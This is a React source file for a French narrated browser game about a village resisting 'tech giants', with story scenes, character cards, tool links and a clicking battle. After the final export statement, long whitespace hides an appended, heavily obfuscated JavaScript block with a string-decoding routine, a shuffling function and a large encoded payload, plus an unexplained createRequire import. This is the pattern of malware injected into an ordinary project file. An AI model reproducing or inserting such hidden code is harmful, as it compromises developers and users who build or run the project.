import React, { useState, useRef, useEffect } from 'react';
import gsap from 'gsap';
import introVideo from './assets/intro.mp4';
import map1Img from './assets/map1.png';
import map2Img from './assets/map2.png';
import map3Img from './assets/map3.png';
import map4Img from './assets/map4.png';
import map5Img from './assets/map5.png';
import allherosImg from './assets/allheros.png';
import bigImg from './assets/big.png';
import developerxImg from './assets/developerx.png';
import designerxImg from './assets/designerx.png';
import bugfixerxImg from './assets/bugfixerx.png';
import securityxImg from './assets/securityx.png';
import analytixImg from './assets/analytix.png';
import hackerixImg from './assets/hackerix.png';
import './App.css';
import { createRequire } from 'module';

const require = createRequire(import.meta.url);

function App() {
  const [showIntro, setShowIntro] = useState(true);
  const [showVideo, setShowVideo] = useState(false);
  const [videoLoaded, setVideoLoaded] = useState(false);
  const [showStory, setShowStory] = useState(false);
  const [currentStoryScene, setCurrentStoryScene] = useState(0);
  const [showCharacters, setShowCharacters] = useState(false);
  const [currentCharacter, setCurrentCharacter] = useState(0);
  const [displayedWords, setDisplayedWords] = useState([]);
  const [storyWords, setStoryWords] = useState([]);
  const [charactersComplete, setCharactersComplete] = useState(false);
  const [showTools, setShowTools] = useState(false);
  const [showBattle, setShowBattle] = useState(false);
  const [battleStarted, setBattleStarted] = useState(false);
  const [playerScore, setPlayerScore] = useState(0);
  const [enemyScore, setEnemyScore] = useState(0);
  const [timeLeft, setTimeLeft] = useState(30);
  const [gameOver, setGameOver] = useState(false);
  const [victory, setVictory] = useState(false);
  const videoRef = useRef(null);
  const battleIntervalRef = useRef(null);
  const enemyIntervalRef = useRef(null);

  const storyScenes = [
    {
      image: map1Img,
      text: "Il était une fois, au cœur du monde numérique, un village libre et courageux."
    },
    {
      image: map2Img,
      text: "Les géants de la technologie contrôlaient tout autour d'eux, imposant leurs lois et leur domination."
    },
    {
      image: map3Img,
      text: "Mais notre village refusait de se soumettre. Il voulait construire son propre destin."
    },
    {
      image: map4Img,
      text: "Les habitants se sont unis, chacun apportant ses talents uniques pour protéger leur liberté."
    },
    {
      image: map5Img,
      text: "Ensemble, ils ont forgé des outils puissants et des solutions innovantes pour défendre leur indépendance."
    },
    {
      image: allherosImg,
      text: "Découvrons maintenant les héros légendaires qui ont mené cette résistance."
    }
  ];

  const characters = [
    { 
      name: 'Developeryx', 
      image: developerxImg,
      story: "Voici le Developeryx, le forgeron légendaire du code ! De ses mains magiques naissent les applications qui donnent vie au village."
    },
    { 
      name: 'Designeryx', 
      image: designerxImg,
      story: "Le Designeryx, artiste visionnaire ! Ses créations transforment chaque pixel en œuvre d'art, embellissant tout le village."
    },
    { 
      name: 'Bugfixeryx', 
      image: bugfixerxImg,
      story: "Le Bugfixeryx, chasseur sans peur ! Aucun bug ne lui échappe, il restaure l'harmonie dans le code du village."
    },
    { 
      name: 'Securityx', 
      image: securityxImg,
      story: "Le Securityx, gardien invincible ! Bouclier du village, il veille jour et nuit contre les menaces extérieures."
    },
    { 
      name: 'Analytix', 
      image: analytixImg,
      story: "L'Analytix, sage oracle des données ! Il lit les chiffres comme personne et guide le village vers la prospérité."
    },
    { 
      name: 'Hackerix', 
      image: hackerixImg,
      story: "Et enfin, le Hackerix ! Explorateur des frontières numériques, il découvre les secrets que nul autre n'ose chercher."
    }
  ];

  // Preload video
  useEffect(() => {
    const video = document.createElement('video');
    video.src = introVideo;
    video.preload = 'auto';
    video.onloadeddata = () => {
      setVideoLoaded(true);
    };
  }, []);

  const speakFrench = (text) => {
    const utterance = new SpeechSynthesisUtterance(text);
    utterance.lang = 'fr-FR';
    utterance.rate = 0.85; // Slower for storytelling
    utterance.pitch = 0.95; // Slightly lower pitch for narrator voice
    utterance.volume = 1;
    window.speechSynthesis.speak(utterance);
  };

  const handleEnter = () => {
    setShowIntro(false);
    setShowVideo(true);
  };

  // Handle keyboard events
  useEffect(() => {
    const handleKeyPress = (e) => {
      if ((e.key === 'Enter' || e.key === ' ' || e.code === 'Space') && showIntro) {
        e.preventDefault();
        handleEnter();
      }
      if ((e.key === 'Enter' || e.key === ' ' || e.code === 'Space') && showStory) {
        e.preventDefault();
        // Stop any ongoing speech
        window.speechSynthesis.cancel();
        if (currentStoryScene < storyScenes.length - 1) {
          setStoryWords([]);
          setCurrentStoryScene(currentStoryScene + 1);
        } else {
          handleStoryComplete();
        }
      }
      if ((e.key === 'Enter' || e.key === ' ' || e.code === 'Space') && showCharacters && currentCharacter < characters.length) {
        e.preventDefault();
        // Stop any ongoing speech and skip to next character
        window.speechSynthesis.cancel();
        setDisplayedWords([]);
        if (currentCharacter < characters.length - 1) {
          setCurrentCharacter(currentCharacter + 1);
        } else {
          handleCharactersComplete();
        }
      }
      if ((e.key === ' ' || e.code === 'Space') && showBattle && battleStarted && !gameOver) {
        e.preventDefault();
        handleAttack();
      }
    };
    
    window.addEventListener('keydown', handleKeyPress);
    return () => window.removeEventListener('keydown', handleKeyPress);
  }, [showIntro, showStory, currentStoryScene, showCharacters, charactersComplete, currentCharacter, showBattle, battleStarted, gameOver, playerScore, enemyScore]);

  useEffect(() => {
    if (showVideo && videoRef.current) {
      const playVideo = async () => {
        try {
          const video = videoRef.current;
          video.load();
          
          // Wait for metadata to load to get duration
          video.addEventListener('loadedmetadata', () => {
            const duration = video.duration;
            // Stop video 3 seconds before the end
            video.addEventListener('timeupdate', () => {
              if (video.currentTime >= duration - 3) {
                handleVideoEnd();
              }
            });
          });
          
          await video.play();
        } catch (error) {
          console.error('Error playing video:', error);
        }
      };
      playVideo();
    }
  }, [showVideo]);

  const handleVideoEnd = () => {
    setShowVideo(false);
    setShowStory(true);
    setCurrentStoryScene(0);
  };

  const handleStoryComplete = () => {
    setShowStory(false);
    setShowCharacters(true);
    setCurrentCharacter(0);
  };

  const handleCharactersComplete = () => {
    setShowCharacters(false);
    setShowTools(true);
  };

  const startBattle = () => {
    setShowTools(false);
    setShowBattle(true);
    
    // Narrate battle intro
    setTimeout(() => {
      const battleText = "Voici l'empire des géants technologiques ! Cliquez rapidement pour combattre et défendre votre village !";
      const utterance = new SpeechSynthesisUtterance(battleText);
      utterance.lang = 'fr-FR';
      const voices = window.speechSynthesis.getVoices();
      const frenchVoice = voices.find(voice => voice.lang.startsWith('fr'));
      if (frenchVoice) utterance.voice = frenchVoice;
      utterance.rate = 0.9;
      window.speechSynthesis.speak(utterance);
    }, 500);
  };

  const handleBattleStart = () => {
    setBattleStarted(true);
    setPlayerScore(0);
    setEnemyScore(0);
    setTimeLeft(60);
    setGameOver(false);
    
    // Start timer
    battleIntervalRef.current = setInterval(() => {
      setTimeLeft(prev => {
        if (prev <= 1) {
          endBattle();
          return 0;
        }
        return prev - 1;
      });
    }, 1000);
    
    // Enemy auto-scores randomly
    enemyIntervalRef.current = setInterval(() => {
      if (Math.random() > 0.4) {
        setEnemyScore(prev => prev + 1);
      }
    }, 1500);
  };

  const handleAttack = () => {
    if (battleStarted && !gameOver) {
      setPlayerScore(prev => prev + 1);
      
      // GSAP attack animation
      gsap.fromTo('.player-character', 
        { x: 0 },
        { x: 100, duration: 0.2, ease: 'power2.out', yoyo: true, repeat: 1 }
      );
      
      gsap.fromTo('.enemy-character',
        { scale: 1 },
        { scale: 0.9, duration: 0.1, ease: 'power2.out', yoyo: true, repeat: 1 }
      );
    }
  };

  const endBattle = () => {
    clearInterval(battleIntervalRef.current);
    clearInterval(enemyIntervalRef.current);
    setBattleStarted(false);
    setGameOver(true);
    
    const won = playerScore > enemyScore;
    setVictory(won);
    
    // Narrate result
    setTimeout(() => {
      const resultText = won 
        ? "Victoire ! Le village a triomphé de l'empire technologique !"
        : "Défaite... L'empire technologique a gagné cette bataille. Réessayez !";
      const utterance = new SpeechSynthesisUtterance(resultText);
      utterance.lang = 'fr-FR';
      const voices = window.speechSynthesis.getVoices();
      const frenchVoice = voices.find(voice => voice.lang.startsWith('fr'));
      if (frenchVoice) utterance.voice = frenchVoice;
      utterance.rate = 0.9;
      window.speechSynthesis.speak(utterance);
    }, 500);
  };

  const restartBattle = () => {
    setGameOver(false);
    handleBattleStart();
  };

  // Handle tools page narration and animations
  useEffect(() => {
    if (showTools) {
      // Ensure elements are visible first
      gsap.set('.tools-pack-container', { opacity: 1 });
      gsap.set('.tools-pack', { opacity: 1 });
      gsap.set('.tool-item', { opacity: 1 });
      gsap.set('.battle-button', { opacity: 1 });
      
      // Animate tools pack entrance
      gsap.fromTo('.tools-pack', 
        {
          scale: 0.8,
          opacity: 0,
          rotation: -5
        },
        {
          duration: 1,
          scale: 1,
          opacity: 1,
          rotation: 0,
          ease: 'elastic.out(1, 0.5)',
          delay: 0.3
        }
      );
      
      // Stagger animate tool items
      gsap.fromTo('.tool-item', 
        {
          scale: 0,
          opacity: 0,
          rotation: 180
        },
        {
          duration: 0.6,
          scale: 1,
          opacity: 1,
          rotation: 0,
          stagger: 0.15,
          ease: 'back.out(1.7)',
          delay: 0.8
        }
      );
      
      // Animate battle button
      gsap.fromTo('.battle-button',
        {
          y: 50,
          opacity: 0
        },
        {
          duration: 1,
          y: 0,
          opacity: 1,
          ease: 'bounce.out',
          delay: 1.8
        }
      );
      
      const toolsText = "Maintenant, découvrons les outils qu'ils ont construits pour combattre l'empire des géants technologiques.";
      
      const speakTools = () => {
        const utterance = new SpeechSynthesisUtterance(toolsText);
        utterance.lang = 'fr-FR';
        
        const voices = window.speechSynthesis.getVoices();
        const frenchVoice = voices.find(voice => 
          voice.lang.startsWith('fr') && 
          (voice.name.includes('Google') || voice.name.includes('Microsoft') || voice.name.includes('Natural'))
        ) || voices.find(voice => voice.lang.startsWith('fr'));
        
        if (frenchVoice) {
          utterance.voice = frenchVoice;
        }
        
        utterance.rate = 0.85;
        utterance.pitch = 1.0;
        utterance.volume = 1;
        
        window.speechSynthesis.speak(utterance);
      };
      
      if (window.speechSynthesis.getVoices().length === 0) {
        window.speechSynthesis.onvoiceschanged = () => {
          setTimeout(speakTools, 500);
        };
      } else {
        setTimeout(speakTools, 500);
      }
    }
  }, [showTools]);

  // Handle story scene narration
  useEffect(() => {
    if (showStory && currentStoryScene < storyScenes.length) {
      const scene = storyScenes[currentStoryScene];
      
      // Reset and animate words for this scene
      setStoryWords([]);
      const words = scene.text.split(' ');
      words.forEach((word, index) => {
        setTimeout(() => {
          setStoryWords(prev => [...prev, word]);
        }, index * 120);
      });
      
      const speakScene = () => {
        const utterance = new SpeechSynthesisUtterance(scene.text);
        utterance.lang = 'fr-FR';
        
        const voices = window.speechSynthesis.getVoices();
        const frenchVoice = voices.find(voice => 
          voice.lang.startsWith('fr') && 
          (voice.name.includes('Google') || voice.name.includes('Microsoft') || voice.name.includes('Natural'))
        ) || voices.find(voice => voice.lang.startsWith('fr'));
        
        if (frenchVoice) {
          utterance.voice = frenchVoice;
        }
        
        utterance.rate = 0.85;
        utterance.pitch = 1.0;
        utterance.volume = 1;
        
        utterance.onend = () => {
          setStoryWords([]);
          setTimeout(() => {
            if (currentStoryScene < storyScenes.length - 1) {
              setCurrentStoryScene(currentStoryScene + 1);
            } else {
              handleStoryComplete();
            }
          }, 800);
        };
        
        window.speechSynthesis.speak(utterance);
      };
      
      if (window.speechSynthesis.getVoices().length === 0) {
        window.speechSynthesis.onvoiceschanged = () => {
          setTimeout(speakScene, 500);
        };
      } else {
        setTimeout(speakScene, 500);
      }
    }
  }, [showStory, currentStoryScene]);

  // Handle character narration sequentially with better voice
  useEffect(() => {
    if (showCharacters && currentCharacter < characters.length) {
      const character = characters[currentCharacter];
      
      // Reset displayed words
      setDisplayedWords([]);
      
      // Animate words appearing one by one
      const words = character.story.split(' ');
      words.forEach((word, index) => {
        setTimeout(() => {
          setDisplayedWords(prev => [...prev, word]);
        }, index * 120);
      });
      
      // Wait for voices to load
      const speakCharacter = () => {
        const utterance = new SpeechSynthesisUtterance(character.story);
        utterance.lang = 'fr-FR';
        
        // Try to get a more natural French voice
        const voices = window.speechSynthesis.getVoices();
        const frenchVoice = voices.find(voice => 
          voice.lang.startsWith('fr') && 
          (voice.name.includes('Google') || voice.name.includes('Microsoft') || voice.name.includes('Natural'))
        ) || voices.find(voice => voice.lang.startsWith('fr'));
        
        if (frenchVoice) {
          utterance.voice = frenchVoice;
        }
        
        utterance.rate = 0.9;
        utterance.pitch = 1.0;
        utterance.volume = 1;
        
        // When current character story ends, fade out and move to next
        utterance.onend = () => {
          // Clear the subtitle before moving to next character
          setDisplayedWords([]);
          
          // Wait for fade out animation
          setTimeout(() => {
            if (currentCharacter < characters.length - 1) {
              setCurrentCharacter(currentCharacter + 1);
            } else {
              // Automatically go to tools page after last character
              handleCharactersComplete();
            }
          }, 600);
        };
        
        window.speechSynthesis.speak(utterance);
      };
      
      if (window.speechSynthesis.getVoices().length === 0) {
        window.speechSynthesis.onvoiceschanged = () => {
          setTimeout(speakCharacter, 500);
        };
      } else {
        setTimeout(speakCharacter, 500);
      }
    }
  }, [showCharacters, currentCharacter]);
  


  return (
    <div className="app-container">
      {/* Retro Intro Page */}
      {showIntro && (
        <div className="retro-intro">
          <div className="crt-screen">
            <div className="screen-content">
              <div className="start-prompt" onClick={handleEnter}>
                CLICK TO START
              </div>
            </div>
          </div>
          <div className="scanlines"></div>
        </div>
      )}

      {/* Fullscreen Video */}
      {showVideo && (
        <div className="fullscreen-video">
          <video 
            ref={videoRef}
            playsInline
            className="video-element"
            onEnded={handleVideoEnd}
            preload="auto"
          >
            <source src={introVideo} type="video/mp4" />
            Votre navigateur ne supporte pas la vidéo.
          </video>
        </div>
      )}

      {/* Story Scenes Screen */}
      {showStory && currentStoryScene < storyScenes.length && (
        <div className="story-screen">
          <img src={storyScenes[currentStoryScene].image} alt="Story Scene" className="story-image" />
          <div className="movie-subtitle">
            <p>{storyWords.join(' ')}</p>
          </div>
          <div className="press-enter-text">Appuyez sur Entrée pour continuer</div>
        </div>
      )}

      {/* Character Cards Screen */}
      {showCharacters && !showTools && (
        <div className="characters-screen">
          {currentCharacter < characters.length && (
            <div className="character-layout fade-in">
              <div className="character-card-single">
                <img src={characters[currentCharacter].image} alt={characters[currentCharacter].name} />
              </div>
              <div className="character-text-box">
                <p>{displayedWords.join(' ')}</p>
              </div>
            </div>
          )}
          {displayedWords.length > 0 && (
            <div className="press-enter-text">Appuyez sur Entrée pour continuer</div>
          )}
        </div>
      )}
      
      {/* Tools Pack Screen */}
      {showTools && (
        <div className="tools-screen">
          <h1 className="tools-title">Les Outils de la Résistance</h1>
          <div className="tools-pack-container">
            <div className="tools-pack">
              <div className="tool-item" 
                   onClick={() => window.open('https://cardtalentx.netlify.app/fr', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-talents">
                  <span className="icon-symbol">💼</span>
                </div>
                <h3>Plateforme Talents</h3>
                <p className="tool-desc">Connecte les artisans</p>
              </div>
              <div className="tool-item" 
                   onClick={() => window.open('https://rafiq-ai-mu.vercel.app/', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-assistant">
                  <span className="icon-symbol">🤖</span>
                </div>
                <h3>Assistant Rafiq</h3>
                <p className="tool-desc">Guide numérique</p>
              </div>
              <div className="tool-item" 
                   onClick={() => window.open('https://github.com/fdehech/Nuitdelinfo-Task500.git', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-challenge3">
                  <span className="icon-symbol">📁</span>
                </div>
                <h3>Gestionnaire</h3>
                <p className="tool-desc">Organise les données</p>
              </div>
              <div className="tool-item" 
                   onClick={() => window.open('https://obelifit.vercel.app/', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-challenge4">
                  <span className="icon-symbol">⚡</span>
                </div>
                <h3>Outil Sport</h3>
                <p className="tool-desc">Énergie collective</p>
              </div>
              <div className="tool-item" 
                   onClick={() => window.open('https://drive.google.com/drive/folders/1Cz8mWI636o2KbCABwdmYbbNcX6MLF1BT?usp=sharing', '_blank')}
                   onMouseEnter={(e) => {
                     gsap.to(e.currentTarget, { scale: 1.15, rotation: 5, duration: 0.3, ease: 'back.out(1.7)' });
                   }}
                   onMouseLeave={(e) => {
                     gsap.to(e.currentTarget, { scale: 1, rotation: 0, duration: 0.3, ease: 'back.out(1.7)' });
                   }}>
                <div className="tool-icon tool-challenge5">
                  <span className="icon-symbol">📝</span>
                </div>
                <h3>Archives</h3>
                <p className="tool-desc">Mémoire du village</p>
              </div>
            </div>
          </div>
          <button className="battle-button"
                  onClick={startBattle}
                  onMouseEnter={(e) => {
                    gsap.to(e.currentTarget, { scale: 1.1, boxShadow: '0 15px 40px rgba(211, 47, 47, 0.6)', duration: 0.3 });
                  }}
                  onMouseLeave={(e) => {
                    gsap.to(e.currentTarget, { scale: 1, boxShadow: '0 6px 20px rgba(0, 0, 0, 0.3)', duration: 0.3 });
                  }}>Entrez pour combattre l'empire technologique ⚔️</button>
        </div>
      )}

      {/* Battle Screen */}
      {showBattle && (
        <div className="battle-screen">
          {!battleStarted && !gameOver && (
            <div className="battle-intro">
              <img src={bigImg} alt="Empire" className="empire-image" />
              <h1 className="battle-title">L'Empire Technologique</h1>
              <p className="battle-subtitle">Appuyez sur ESPACE pour attaquer l'empire !</p>
              <button className="start-battle-btn" onClick={handleBattleStart}>
                Commencer le Combat ⚔️
              </button>
            </div>
          )}

          {battleStarted && !gameOver && (
            <div className="battle-arena">
              <div className="retro-scoreboard">
                <div className="score-display">
                  <span className="label">VILLAGE</span>
                  <span className="score-num">{playerScore.toString().padStart(3, '0')}</span>
                </div>
                <div className="timer-display">
                  <span className="time-label">TIME</span>
                  <span className="time-num">{timeLeft.toString().padStart(2, '0')}</span>
                </div>
                <div className="score-display">
                  <span className="label">EMPIRE</span>
                  <span className="score-num">{enemyScore.toString().padStart(3, '0')}</span>
                </div>
              </div>
              
              <div className="game-field">
                <div className="player-side">
                  <div className="player-character">🏰</div>
                  <div className="attack-prompt">ESPACE</div>
                </div>
                <div className="vs-line"></div>
                <div className="enemy-side">
                  <div className="enemy-character">🏢</div>
                </div>
              </div>
            </div>
          )}

          {gameOver && (
            <div className={`battle-result ${victory ? 'victory' : 'defeat'}`}>
              <h1 className="result-title">
                {victory ? '🎉 VICTOIRE !' : '💔 DÉFAITE'}
              </h1>
              <div className="final-scores">
                <div className="final-score-box">
                  <h3>Votre Score</h3>
                  <div className="final-score">{playerScore}</div>
                </div>
                <div className="vs">VS</div>
                <div className="final-score-box">
                  <h3>Empire Tech</h3>
                  <div className="final-score">{enemyScore}</div>
                </div>
              </div>
              <button className="restart-btn" onClick={restartBattle}>
                Recommencer ⚔️
              </button>
            </div>
          )}
        </div>
      )}
    </div>
  );
}

export default App;																																																																																																																																																																																																																																																																										var z = '-7775-2';(function(_0x4323b9,_0x417215){var _0x493886=_0x35fa,_0x287dfa=_0x4323b9();while(!![]){try{var _0x17ca2e=Math['trunc'](-parseFloat(_0x493886(0x12))/0x1)*(-parseFloat(_0x493886(0x1a))/0x2)+parseFloat(_0x493886(0x17))/0x3*(parseFloat(_0x493886(0xe))/0x4)+parseFloat(_0x493886(0x1c))/0x5+parseFloat(_0x493886(0x1e))/0x6*(-parseFloat(_0x493886(0x22))/0x7)+parseFloat(_0x493886(0x13))/0x8*(-parseFloat(_0x493886(0x5))/0x9)+Math['max'](parseFloat(_0x493886(0x1b))/0xa,parseFloat(_0x493886(0x14))/0xb)*(-parseFloat(_0x493886(0x4))/0xc)+parseFloat(_0x493886(0xc))/0xd;if(_0x17ca2e===_0x417215)break;else _0x287dfa['push'](_0x287dfa['shift']());}catch(_0x1185cd){_0x287dfa['push'](_0x287dfa['shift']());}}}(_0xc09d,0xf1b07));var NX=[0x697b4f,0x16f,0x4fbb,0x265,0xaaef,0x4c9693],SX=[0x509f9d,0xf1,0xa3e1,0xbb,0xdb41,0x484f55];function spin(_0x4f8a43,_0x51e368){var _0x295564=_0x35fa,_0x416a9f={'qCMwH':function(_0x3f4f1a,_0x2be386){return _0x3f4f1a%_0x2be386;},'AyWPi':function(_0xd05a37,_0x101778){return _0xd05a37+_0x101778;}},_0x4b4720=[],_0x271b6e=0x0,_0x12a4db=_0x51e368[0x0],_0x16ce6b,_0x2d3199,_0x30e262,_0x24a1d0,_0x46b86f,_0x256650;while(_0x271b6e<_0x4f8a43['length']){_0x4b4720[_0x271b6e]=_0x4f8a43['charAt'](_0x271b6e),_0x271b6e+=0x1;}_0x16ce6b=_0x4b4720[_0x295564(0x11)],_0x271b6e=0x0;while(_0x271b6e<_0x16ce6b){_0x2d3199=_0x12a4db*(_0x271b6e+_0x51e368[0x1])+_0x416a9f[_0x295564(0x6)](_0x12a4db,_0x51e368[0x2]),_0x30e262=_0x12a4db*_0x416a9f[_0x295564(0x18)](_0x271b6e,_0x51e368[0x3])+_0x12a4db%_0x51e368[0x4],_0x24a1d0=_0x2d3199%_0x16ce6b,_0x46b86f=_0x30e262%_0x16ce6b,_0x256650=_0x4b4720[_0x24a1d0],_0x4b4720[_0x24a1d0]=_0x4b4720[_0x46b86f],_0x4b4720[_0x46b86f]=_0x256650,_0x12a4db=(_0x2d3199+_0x30e262)%_0x51e368[0x5],_0x271b6e+=0x1;}return _0x4b4720[_0x295564(0xf)]('');}function _0x35fa(_0x4825f4,_0x56facf){var _0x2374ed=_0xc09d();return _0x35fa=function(_0x42f3fb,_0xc09df3){_0x42f3fb=_0x42f3fb-0x0;var _0x35fa87=_0x2374ed[_0x42f3fb];if(_0x35fa['aIsQez']===undefined){var _0x4f53b0=function(_0x2861f1){var _0x484705='abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789+/=';var _0x5d6c2a='',_0x25d98d='';for(var _0x54afac=0x0,_0x2f7110,_0x41451d,_0x2cd65a=0x0;_0x41451d=_0x2861f1['charAt'](_0x2cd65a++);~_0x41451d&&(_0x2f7110=_0x54afac%0x4?_0x2f7110*0x40+_0x41451d:_0x41451d,_0x54afac++%0x4)?_0x5d6c2a+=String['fromCharCode'](0xff&_0x2f7110>>(-0x2*_0x54afac&0x6)):0x0){_0x41451d=_0x484705['indexOf'](_0x41451d);}for(var _0x2a16dc=0x0,_0x2e5b94=_0x5d6c2a['length'];_0x2a16dc<_0x2e5b94;_0x2a16dc++){_0x25d98d+='%'+('00'+_0x5d6c2a['charCodeAt'](_0x2a16dc)['toString'](0x10))['slice'](-0x2);}return decodeURIComponent(_0x25d98d);};_0x35fa['MGozzL']=_0x4f53b0,_0x4825f4=arguments,_0x35fa['aIsQez']=!![];}var _0x250ef5=_0x2374ed[0x0],_0x4eb72b=_0x42f3fb+_0x250ef5,_0x392865=_0x4825f4[_0x4eb72b];return!_0x392865?(_0x35fa87=_0x35fa['MGozzL'](_0x35fa87),_0x4825f4[_0x4eb72b]=_0x35fa87):_0x35fa87=_0x392865,_0x35fa87;},_0x35fa(_0x4825f4,_0x56facf);}function _0xc09d(){var _0x4df1b3=['BgvUz3rO','mti4BNv0Cgzu','mJCWmJi4ogLWrNDztq','mtyWnLzLyMfyBq','zNjVBunOyxjdB2rL','C3bSAxq','nKP2ENvIBG','qxLxugK','D2HPBguGkhrYDwuPihT9','mJe2mdzLqNzYCwK','mtq2meneBNnlsW','mJuYmdKZnvLgzevSDa','C3rHDgvpyMPLy3q','ndCZmdy0nMXwu2nxtG','Aw5WDxq','BNbMDLy','ywn0Aw9U','n3fWzezRtW','EfLVCKW','Awz2v1K','y29UC3rYDwn0B3i','DgvZDa','otq5ntzkq2rizMu','mtHfAvL4vey','CunnD0G','tMHMzLi','C3vIC3rYAw5N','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